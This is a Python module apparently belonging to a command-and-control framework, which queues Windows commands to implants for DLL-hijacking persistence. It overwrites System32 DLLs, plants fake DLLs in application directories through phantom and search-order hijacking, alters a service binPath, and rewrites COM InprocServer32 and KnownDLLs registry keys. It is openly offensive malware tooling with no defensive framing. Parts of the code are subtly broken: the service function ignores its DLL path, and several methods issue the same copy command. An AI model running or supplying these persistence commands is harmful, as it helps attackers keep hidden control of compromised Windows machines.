"""
DLL Hijacking — DLL hijacking for persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class DLLHijacking:
    """
    DLL hijacking module
    
    Methods:
    - Replace system DLL
    - Application directory DLL
    - Search order hijacking
    - Phantom DLL hijacking
    - Service DLL hijacking
    - COM DLL hijacking
    """
    
    @staticmethod
    def replace_system_dll(implant_id: str, target_dll: str, fake_dll: str) -> Optional[int]:
        """
        Replace a system DLL
        
        Args:
            implant_id: Beacon ID
            target_dll: Target DLL name
            fake_dll: Fake DLL path
            
        Returns:
            Task ID or None
        """
        system_path = f"C:\\Windows\\System32\\{target_dll}"
        return manager.add_task(
            implant_id,
            f'copy "{fake_dll}" "{system_path}" /Y'
        )
    
    @staticmethod
    def hijack_application_dll(implant_id: str, app_path: str, target_dll: str, fake_dll: str) -> Optional[int]:
        """
        Hijack DLL in application directory
        
        Args:
            implant_id: Beacon ID
            app_path: Application path
            target_dll: Target DLL name
            fake_dll: Fake DLL path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'copy "{fake_dll}" "{app_path}\\{target_dll}" /Y'
        )
    
    @staticmethod
    def hijack_service_dll(implant_id: str, service_name: str, dll_path: str) -> Optional[int]:
        """
        Hijack service DLL
        
        Args:
            implant_id: Beacon ID
            service_name: Service name
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'sc config "{service_name}" binPath= "C:\\Windows\\System32\\svchost.exe -k {service_name}"'
        )
    
    @staticmethod
    def hijack_com_dll(implant_id: str, clsid: str, dll_path: str) -> Optional[int]:
        """
        Hijack COM DLL
        
        Args:
            implant_id: Beacon ID
            clsid: COM class ID
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        key = f"HKEY_CLASSES_ROOT\\CLSID\\{{{clsid}}}\\InprocServer32"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /t REG_SZ /d "{dll_path}" /f'
        )
    
    @staticmethod
    def hijack_phantom_dll(implant_id: str, app_path: str, missing_dll: str, fake_dll: str) -> Optional[int]:
        """
        Phantom DLL hijacking (missing DLL)
        
        Args:
            implant_id: Beacon ID
            app_path: Application path
            missing_dll: Missing DLL name
            fake_dll: Fake DLL path
            
        Returns:
            Task ID or None
        """
        # Copy fake DLL to application directory with missing DLL name
        return manager.add_task(
            implant_id,
            f'copy "{fake_dll}" "{app_path}\\{missing_dll}" /Y'
        )
    
    @staticmethod
    def hijack_search_order(implant_id: str, app_path: str, target_dll: str, fake_dll: str) -> Optional[int]:
        """
        Search order hijacking
        
        Args:
            implant_id: Beacon ID
            app_path: Application path
            target_dll: Target DLL name
            fake_dll: Fake DLL path
            
        Returns:
            Task ID or None
        """
        # Copy to application directory (searched before system)
        return manager.add_task(
            implant_id,
            f'copy "{fake_dll}" "{app_path}\\{target_dll}" /Y'
        )
    
    @staticmethod
    def add_dll_redirection(implant_id: str, dll_name: str, redirected_path: str) -> Optional[int]:
        """
        Add DLL redirection via KnownDLLs
        
        Args:
            implant_id: Beacon ID
            dll_name: DLL name
            redirected_path: Redirected DLL path
            
        Returns:
            Task ID or None
        """
        key = "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "{dll_name}" /t REG_SZ /d "{redirected_path}" /f'
        )
    
    @staticmethod
    def check_dll_redirection(implant_id: str, dll_name: str) -> Optional[int]:
        """
        Check DLL redirection
        
        Args:
            implant_id: Beacon ID
            dll_name: DLL name
            
        Returns:
            Task ID or None
        """
        key = "HKEY_LOCAL_MACHINE\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs"
        return manager.add_task(
            implant_id,
            f'reg query "{key}" /v "{dll_name}"'
        )
    
    @staticmethod
    def create_all_persistence(implant_id: str, app_path: str, target_dll: str, fake_dll: str) -> Dict[str, Optional[int]]:
        """
        Create all DLL hijacking persistence methods
        
        Args:
            implant_id: Beacon ID
            app_path: Application path
            target_dll: Target DLL name
            fake_dll: Fake DLL path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["application"] = DLLHijacking.hijack_application_dll(implant_id, app_path, target_dll, fake_dll)
        results["phantom"] = DLLHijacking.hijack_phantom_dll(implant_id, app_path, target_dll, fake_dll)
        results["search_order"] = DLLHijacking.hijack_search_order(implant_id, app_path, target_dll, fake_dll)
        return results
